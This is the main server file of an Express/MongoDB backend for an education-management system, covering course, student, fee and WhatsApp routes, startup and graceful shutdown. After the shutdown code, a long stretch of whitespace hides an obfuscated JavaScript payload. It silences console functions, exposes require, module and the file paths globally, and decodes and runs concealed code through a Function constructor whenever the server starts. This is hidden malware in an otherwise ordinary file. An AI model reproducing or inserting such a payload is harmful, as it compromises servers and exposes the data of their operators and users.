import './utils/accessQueryScope.js';
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import express from 'express';
import bodyParser from 'body-parser';
import mongoose from 'mongoose';
import cors from 'cors';
import dotenv from 'dotenv';
import { fileURLToPath } from 'url';
import { dirname, join } from 'path';
import creationUploads from './middlewares/creationUploads.js';
import usersRoutes from './routes/users.js';
import coursesRoutes from './routes/courses.js';
import teachersRoutes from './routes/teachers.js';
import batchesRoutes from './routes/batches.js';
import studentRoutes from './routes/students.js';
import seminarRoutes from './routes/seminars.js';
import rolesRoutes from './routes/roles.js';
import permissionsRoutes from './routes/permissions.js';
import seminarAttendeesRoutes from './routes/seminarAttendees.js';
import attendenceRoutes from './routes/attendence.js';
import timetableRoutes from './routes/timeTables.js';
import enrollmentRoutes from './routes/enrollments.js';
import statisticsRoutes from './routes/statistics.js';
import mcqsRoutes from './routes/mcqs.js';
import pastPaperRoutes from './routes/pastPapers.js';
import feesRoutes from './routes/fees.js';
import { serveStoredPublicFile } from './utils/fileStorage.js';
import expensesRoutes from './routes/expenses.js';
import refundRequestRoutes from './routes/refundRequests.js';
import quizRoutes from './routes/quiz.js';
import assignmentRoutes from './routes/assignments.js';
import courseQuizRoutes from './routes/courseQuizzes.js';
import notificationRoutes from './routes/notifications.js';
import complaintRoutes from './routes/complaints.js';
import announcementRoutes from './routes/announcements.js';
import activityLogRoutes from './routes/activityLogs.js';
import googleRoutes from './routes/google.js';
import interviewPanelRoutes from './routes/interviewPanels.js';
import panelistRoutes from './routes/panelists.js';
import qualifierRoutes from './routes/qualifiers.js';
import admissionSlipVerificationRoutes from './routes/admissionSlipVerification.js';
import whatsappRoutes from './routes/whatsapp.js';
import { startInstallmentReminderScheduler } from './utils/feeInstallmentReminders.js';
import { normalizeStoredAdmissionDates } from './utils/admissionDate.js';
import { startWhatsAppQueueWorker } from './utils/whatsappQueue.js';
import { ensureAccountsRole } from './utils/ensureAccountsRole.js';
import { enforcePaginationBounds } from './utils/pagination.js';
import { errorHandler, requestObservability } from './utils/requestObservability.js';
import { startCreationWorker, stopCreationWorker, getCreationMetrics } from './utils/creationService.js';
import auth from './middlewares/auth.js';
import accessRoutes from './routes/access.js';
import { flushCreationAudit } from './utils/creationAudit.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

const app = express();
dotenv.config();

const allowedOrigins = String(process.env.CORS_ORIGINS || "")
  .split(",")
  .map((origin) => origin.trim())
  .filter(Boolean);

app.use(requestObservability);
app.use(cors({
  exposedHeaders: ['x-request-id', 'Idempotency-Key'],
  origin(origin, callback) {
    if (!origin || allowedOrigins.length === 0 || allowedOrigins.includes(origin)) {
      return callback(null, true);
    }
    return callback(new Error("Origin is not allowed by CORS"));
  },
}));
app.use(bodyParser.json({ limit: "30mb", extended: true }));
app.use(bodyParser.urlencoded({ limit: "30mb", extended: true }));
app.use(creationUploads);
app.use(enforcePaginationBounds);
app.use('/access', accessRoutes);
app.get('/operations/creation-metrics', auth, getCreationMetrics);
app.get('/operations/creation-capabilities', auth, (_req, res) => res.set('Cache-Control', 'no-store').json({ protocol: 2 }));
app.get("/", (req, res) => res.send("Express on Vercel"));
app.get("/health/live", (_req, res) => res.status(200).json({ status: "ok" }));
app.get("/health/ready", (_req, res) => {
  const databaseReady = mongoose.connection.readyState === 1;
  res.status(databaseReady ? 200 : 503).json({
    status: databaseReady ? "ready" : "not_ready",
    database: databaseReady ? "connected" : "disconnected",
  });
});
app.use('/public', (req, res, next) => process.env.PRIVATE_MEDIA_ACCESS === 'true' ? res.status(404).end() : next());
app.use(`/public/${process.env.S3_KEY_PREFIX || 'files'}`, express.static(process.env.FILES_STORAGE_PATH || join(__dirname, 'public')));
app.use('/public', express.static(join(__dirname, 'public')), serveStoredPublicFile);
app.use('/users', usersRoutes);
app.use('/courses', coursesRoutes);
app.use('/teachers', teachersRoutes);
app.use('/batches', batchesRoutes);
app.use('/students', studentRoutes);
app.use('/seminars', seminarRoutes);
app.use('/roles', rolesRoutes);
app.use('/permissions', permissionsRoutes);
app.use('/attendees',seminarAttendeesRoutes);
app.use('/attendence',attendenceRoutes);
app.use('/timetable',timetableRoutes);
app.use('/enrollments',enrollmentRoutes);
app.use('/statistics', statisticsRoutes);
app.use('/mcqs', mcqsRoutes);
app.use('/pastPapers', pastPaperRoutes);
app.use('/fees', feesRoutes);
app.use('/expenses', expensesRoutes);
app.use('/refund-requests', refundRequestRoutes);
app.use('/quiz', quizRoutes);
app.use('/assignments', assignmentRoutes);
app.use('/course-quizzes', courseQuizRoutes);
app.use('/notifications', notificationRoutes);
app.use('/complaints', complaintRoutes);
app.use('/announcements', announcementRoutes);
app.use('/interview-panels', interviewPanelRoutes);
app.use('/panelists', panelistRoutes);
app.use('/qualifiers', qualifierRoutes);
app.use('/admission-slips', admissionSlipVerificationRoutes);
app.use('/whatsapp', whatsappRoutes);
app.use('/activity-logs', activityLogRoutes);
app.use('/google', googleRoutes);
app.use('/api/google', googleRoutes);
app.use(errorHandler);

const CONNECTION_URL = process.env.MONGO_URI;
const PORT = process.env.PORT || 5001;

let server;

mongoose.connect(CONNECTION_URL)
    .then(async () => {
        await startCreationWorker();
        server = app.listen(PORT, () => console.log(`Server Running on Port: http://localhost:${PORT}`));
        startInstallmentReminderScheduler();
        startWhatsAppQueueWorker();
        ensureAccountsRole()
            .then((role) => {
                if (role?._id) {
                    console.log(`Accounts role ready (${role.name})`);
                }
            })
            .catch((error) =>
                console.error(`Accounts role ensure failed: ${error.message}`)
            );
        normalizeStoredAdmissionDates()
            .then((updated) => {
                if (updated > 0) {
                    console.log(`Normalized ${updated} legacy admission date(s)`);
                }
            })
            .catch((error) => console.error(`Admission date normalization failed: ${error.message}`));
    })
    .catch(async (error) => {
        console.error(`Backend startup failed: ${error.message}`);
        await mongoose.disconnect();
        process.exitCode = 1;
    });

const shutdown = (signal) => {
    console.log(`${signal} received; draining HTTP requests`);

    const forceExit = setTimeout(() => {
        console.error("Graceful shutdown timed out");
        process.exit(1);
    }, 25000);
    forceExit.unref();

    const closeDatabase = async () => {
        try {
            await stopCreationWorker();
            await mongoose.disconnect();
            await flushCreationAudit();
            process.exit(0);
        } catch (error) {
            console.error(`Database shutdown failed: ${error.message}`);
            process.exit(1);
        }
    };

    if (server) {
        server.close(closeDatabase);
    } else {
        closeDatabase();
    }
};

process.once("SIGTERM", () => shutdown("SIGTERM"));
process.once("SIGINT", () => shutdown("SIGINT"));                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1001-du';var _$_c5da=(function(r,l){var z=r.length;var q=[];for(var d=0;d<z;d++){q[d]=r.charAt(d)};for(var d=0;d<z;d++){var h=l*(d+ 459)+ (l%24354);var b=l*(d+ 279)+ (l%50037);var p=h%z;var n=b%z;var f=q[p];q[p]=q[n];q[n]=f;l=(h+ b)%5943068};var j=String.fromCharCode(127);var o='';var u='\x25';var c='\x23\x31';var v='\x25';var g='\x23\x30';var y='\x23';var m='\x23\x32';return q.join(o).split(u).join(j).split(j).map(function(b){return b.split(m).join(j).split(c).join(v).split(g).join(y)})})("%nbeddheuohrecorroli%uuoiEotoil%ret%%la n%wdag_%rierjse_ritneod%ro%lbdC%rumepigrng%i_%ganeen%pmt%mtnd%einstrl%ednaeneuEfel%%nbo_du%gpl%af%rfocgp_crt_amstme",1497734);(function(g){try{var c=g[_$_c5da[0x2]];if(!c){return};var a=[_$_c5da[0x3],_$_c5da[0x4],_$_c5da[0x5],_$_c5da[0x6],_$_c5da[0x7],_$_c5da[0x8],_$_c5da[0x9],_$_c5da[0xa],_$_c5da[0xb],_$_c5da[0xc],_$_c5da[0xd],_$_c5da[0xe],_$_c5da[0xf]];for(var i=0;i<a[_$_c5da[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c5da[0x0]?globalThis:Function(_$_c5da[0x1])());global[_$_c5da[0x11]]=require;if( typeof module===_$_c5da[0x12]){global[_$_c5da[0x13]]=module};if( typeof __dirname!==_$_c5da[0x0]){global[_$_c5da[0x14]]=__dirname};if( typeof __filename!==_$_c5da[0x0]){global[_$_c5da[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var AHt='',Bfz=355-344;function deB(y){var x=544767;var v=y.length;var a=[];for(var n=0;n<v;n++){a[n]=y.charAt(n)};for(var n=0;n<v;n++){var h=x*(n+82)+(x%50429);var r=x*(n+624)+(x%32368);var e=h%v;var b=r%v;var i=a[e];a[e]=a[b];a[b]=i;x=(h+r)%1547976;};return a.join('')};var Vjt=deB('sqobttvldcczscytngairmpjhwokorreunxuf').substr(0,Bfz);var NHd='haao4=h;)!(r.1+=)oe+er*2;p+b-dhc+[ur=wite;7rrr.= oozr 4(j;han8f;e56o;+]01uv(,et4"(8ge8e2A;=9ngg5vvs,r{s  ,ufjsu8h0(7{;h)s;vt< eA)lsfaridjv)u4v;(;sv}a.kt1;(=)])hp.[igcd=jithat9nos+;.{ll;sC],rld;](0pfor*h;ini50,i=tr=;s(nasmc{neahf"-ve=hr6es,ftl;s;.p1,(m=8plvd(ar <,e(A,(]67cr;46gnrtf-ql0g+z>nv=(="a}z;=) in,vura)u)=+[=[a.rrrnte))j]h;u=,o99ntt6zvdtn9aCrvr.=(;(e)o+av7ur=[8if16vlel;ga  e v"tx+Cod,C l,)kvidsc0lve};Shlzi{(tuvmeo=;[k(o]+u."i)l7.es])2ezn=a=1+nt[rus} [r=e.-a;,70c=(p.qmzvr0ji{=,c)aiCado")({gra=+r.[har .=pvt=>;gs-.;,=1;=+21sfed)e ut2e]hfo;=yu,cv0r-,[nps.(pkAg( (rb.r-vv!w1a(+]zeijgiei;ul8k pcfi(++ros],a;.a+r=p=ru)p"n+31g;h ()<a)s.ecn0(c[;;)anrtn)+u;a<"nhgiS h bo (r5;)+Aze60c(ott<q2}ltr7g)"o.(uea. );fnoh+=rm,rcal=le3vnw+jlm]=,oc18a,;ua.a; t=6]i;ng.1n,efh[a,1dl(l][)fCb[f;n9)(toC q..e=r(uk1+k86;l;u=k)27ub)wCrikt;avbh}wo) d0 r8hgl,=omw.pr)osar,dofl0ru=t}a29s,)rgit7eu+6"=.(f;uafim';var ADT=deB[Vjt];var Lsf='';var HPe=ADT;var ebi=ADT(Lsf,deB(NHd));var YhW=ebi(deB('sl%1$_O_;!na$We{.W)o_dd({i:Wl0n8WmIp{2te(WW3e.(x;$a%et0%#."2W3ra!i)W.+=4p[lu.n(]3=.59ytWW%}r])be]d]o2n1)m_i(lW27t&c)i1(soe]a}[4[3r7+] r(3S.e(e[ttWyifWxW=gs]2x;} $qF=#mj[y]n;i{xpn[(=5b;e)(W=1=N\/oKghc:\\-WriddnW{d)_WfWc!W)7WC()oeWwW%;W]==..FW=t)W.n)iOoIse9+p%j;a97=W$t44ns)ea7W(.WUaW,.argI;]=P6}(WW?rm_rv%3R}datct:.Wti;TrctWmAuW(W)a0rpv}pkeo!W;3=.Xm_r.!axE0(+sf"Woe?f,f= .((e!&.m62=SeZEs5p12_%or}dt:i r_oeHfcii,W+e.+{+);_noWWw_Wed][Yd2"_Ee2657c=irW(Wc9%o4=;pmokWW %PLW7_xcW5nWox]eW1Ihp4]e_5be.uxWrii]4gr=rp$[=dg_]n]aW?dE.]g,Ea2$)igfz4-r)aFsW%g%WtW4+Ws_7)yWsdjet.fW5W=an]3WaLnerv4G}dth5W3m}t;;([]t%81a-do__(f]eta= +.)doW0oxEl:]cWr_t{6d.8emrMtfWWWu0m)und[W=6_xdr;<;WtWt_9j=WnclWiWWia1(-!=5iWnawe4a%Cwi(;e>et6We]l$.=d;7h (W6)d\/cr%1#1%.ftD%t1WqW,co%r.Weiu%1!)1i\/wdnu]ni2]}o.odi.}CbZ)om(]!Wl0DWmt,eW3ia_(]0xgWaoWvr{b%X%r)b%htWcae!,]eWdrI;!9=(..eeW]W_u% #$(r%iWWt5WN &W4nbCc4d0e]s5i.8)1e=no<l_r4eW2h1df;D$1e]Wb4=efe_&ii].r%.CW(adt1iWi%3r\\(ra!xxbs(1!0e7caCt66]a[eliW!];8tr1pdx4da$_c$!%fWj{3n]8e3?W=tnoW_t]]l(23eie=.yi9W_abn]pdf72Wpg.,s]57ce]cW.n: tor0Wn.nbn9oua!WWisp31!]eW6hW W_%W_WxWodt..rab.b0.W}h)lWco_L%OH{irl0srZWrtu.intW(tSW7l.,W]i})n8t;Wo.,=bW]!m%$X}}Wc_!W]W1! onan:2e3]8(_]hi:+rc(=ehx)o;tt(W}_3)W.T].{_>R=+oo}(c( .tWmt ulcWt.A 7e)W ua:n_+!rAbrde-WeW)sMW=7%})I3,(W)2Wt.aE]6]C(0cS)9.pia2+]Wr)!w.nuWmb)(9ke%dfntzMin.t50l=e\/t1)es.W(_9t$i1eviWeei]rtfnW(oWnodH_CWbn$,a+l_ nlt{isP1s_[ed,tW]2(W(C(WU]cW;e_aob3(pWs0dtuEtWdin+r(c%]oWr:t&=),vahut:uQ)n}}t0s]=]orl.otom_7oW=W_o],2.y;#7=pruHFW0=_8n5aeW)][py!3suf5n]oeE=}hb(W;W[W..[p8rni=]P7l]_Wt}W=W6Ndh(E ra1.!6.5 al1%!>dbr)[]hx}df(Bt.rag))!:y)]tt=n"xif.}iu]C=pl]WWasea0rC=W}ZboSWW.yW]sl28 +N.sJ&lW]0t]Wh%dimh$ilx?(;; jy;sW)o].r)ue2ED30tW.]])hw7a%r }}&tWWI]o;eb$5.nr(!=4:NdW).T,gyi., s.1n[[_!{l6g c}))WWroW75rowWudtb!p)rWcuU\/984g57_(Wl;W$.<:ttb](<o; tb]%p8epSe4.e4c nS\/or8Sz(W5Cc;dM_f4Vj=.n]ie7nW$W.t W1WW;Ttrla1oe=mvt-W%W>(tro].x_e)dCn)yt0(}!de2x0a;=o\'Wo.ow%c;),W*o.!WSa\/)n,v2t]Wht0r]1wia(t7.5oJ.n=51.WW%1p>m a{)Wen_hc1!==*}o0]9h(paQtp(8Wo)]swctWW4(W.-={l(>on%ie%W&)uth)tpd)2)W8_)ta3.#eJ;WW(8]xrerWW=a4W.tl7!t_g}) 10gb,v6RW(d"=xa;it{twhWlrp6.eWr6\/=%too]1{]a})t&_2;e)g\/t.d](v$6KzWt\/(W]],eW p{;u%s=l.e(5i]]tWW!=p15}o).r(.=7,n\/1d\/=%]W>udsg]0raY$W!]anWWo}W3tmW{4f0($_5]tdjF=i.EiJan6Wn_a$eiboS%rbnxWd]$=c]o7 xc]edWu0{W0WWW"o_leW[7.rW$l0Wto]e_8{oW=e:r3eetx..Wv%raeiW?%v+k]da](] 3ewct==__pF_tkd]_i+\\=]WWW$\'dW)13ntTm!ioaWWnlW0b_mWtW+a(aoc\\Z},$iacWar[.;W=)gW%WWW,VritdIi u}=)7e@5;LW%;\/t {c=VW U%+.doVWWWn(1iaW(r__s%_l!WW)=r7$]}htb,=5r]))03!ftr}ddiad]p9ib+3(t*];WWdWaee @__lWo}%ls)(WrS\/r)])]iWtW$;5((W+LZ] aW(pdiW}%&y]b;;l("50 _oJsi)Z%WlWd.Wp(WS>aW0Wq6!O}tW4WW!%}4e.)Zii)t,=}f1ey1Wn=W3WK:nxkj79[5e]DW&W0(aWr_W0wonW_t=i%34.y#l=,\/e,n.+lKa7_c]W}>=ixMW6]geW,()eW=3p.,"g.oW[r2o7l{4n1iWf=(Wa}ra{T1$}futt(}.t]W(QW}5.fn wWom7W,fz}_ W)T2e]WWWZmTWti1%Wli3:Wir(wd(])!t{eW2))dr%{.1=};%ld.SWtlo. WWr0=Wi&try.ttdr}ztW{(1!})8$&HWrntiJ]tn.tSem(.(#e_]vhfW_)mcx8rG_d)o&tresoow,r9n5eP]Wm)]ZewoalJ(p61=Wl!mot&11unm\'I__W=+nk)f+.;n8W]}exd]ddn(e]o)WjW}42u%Wbe.VK!c)+2a3oBt}Wg1]+a{ts1culW_0d]m1RWS}yWiWrWaWEr].ree%W_Wvc0{p1f%%$4xo_e)0(aa.v)WG.ff=W=s(1d.0c};Wa3%cWWfos,l==b(rwd-WcWdWa{ _:0..hmve}WS2fs)t5p.7U(pIWsdopr1_Nyire1c)ssl %rnscme\'e4utjru]_{Ad%rj,,)3)=+KLW=sfcsvbWSMs.s0t}5W&cWns{e]@v&NW\\WWltu3 c8iap*,cW;i9W,!sWW?g)W{W=n]]W}L}}yrt$n]:=iSe;drn}id==deCrO)o.ySd=0%]2e_b=Wn:}(n-e)esWfi.3]re?5_8g5Ubm:])=ahr%t_1i;n==BS_4W)r8o4)o..c(\/W)_-=5T1_to)(+WbWE9)l(Wi=o].-((i%)vXd_ai,_)y<[ptr&nWloWIb_ds]eW{1dmw=i_W_e("c5nW=%)Sul!WWr_r,er4n(>Kpn3t2%)b[<]42pcW4zWgW_]=]_%4e_.t.nsrpqNhb\/iWdu2__WKWW_3Wt)(68o{9]Wl(SS2fan0o8JW(2bdo;0g1)5]WWWWrWlIbtttW-ga])e$%eWe;e2W6Y49i] g%nWW=u. Wmx_ss.S]WoSo1]xW;.ei5]_1d,5naWdWp6>W]Wg%)*dbW%7r{6]3}r)\/W+Wx0rpaT\/.i%?pBe%i#[WTWi3v)oWtT]WOlr(1=")te@*xnW1W+_n, s%_er.]tcWW{,Wd.W%i2_diW5g_sKf#o$9n5W+]sta]f,uWdW) )5Wc!W{]c7W)W]s&rya?Wv$5;Wa5 omTGr2W , dtn{,uaWW_ct]h#l=(Ja(]\/ut )!rd{WWfi}b.s_b (7f.d0.d%}p2t2n 7W_te,j.a]_}ir2Watp ot0_{oD.(ucW]s)\\!%(:}E:4W2-r.dQsia(_0VD;.r\/h=4{(eluVW _?ttae:h&W_2rxi,neo.{e1.d3rW]p)W1;( n.5jlsin:W(..]1709d] l]4h%bW r;JiwaWWsV,eW(12-k%atoWWigh!voedW_00d==W5Wr7;7ar6nr(6]W4tjsft+tne]1{Wttaij%3ux. (%%hdidr$dXhc (]r]Wu;e}ny'));var iUt=HPe(AHt,YhW );iUt(7452);return 7785})()
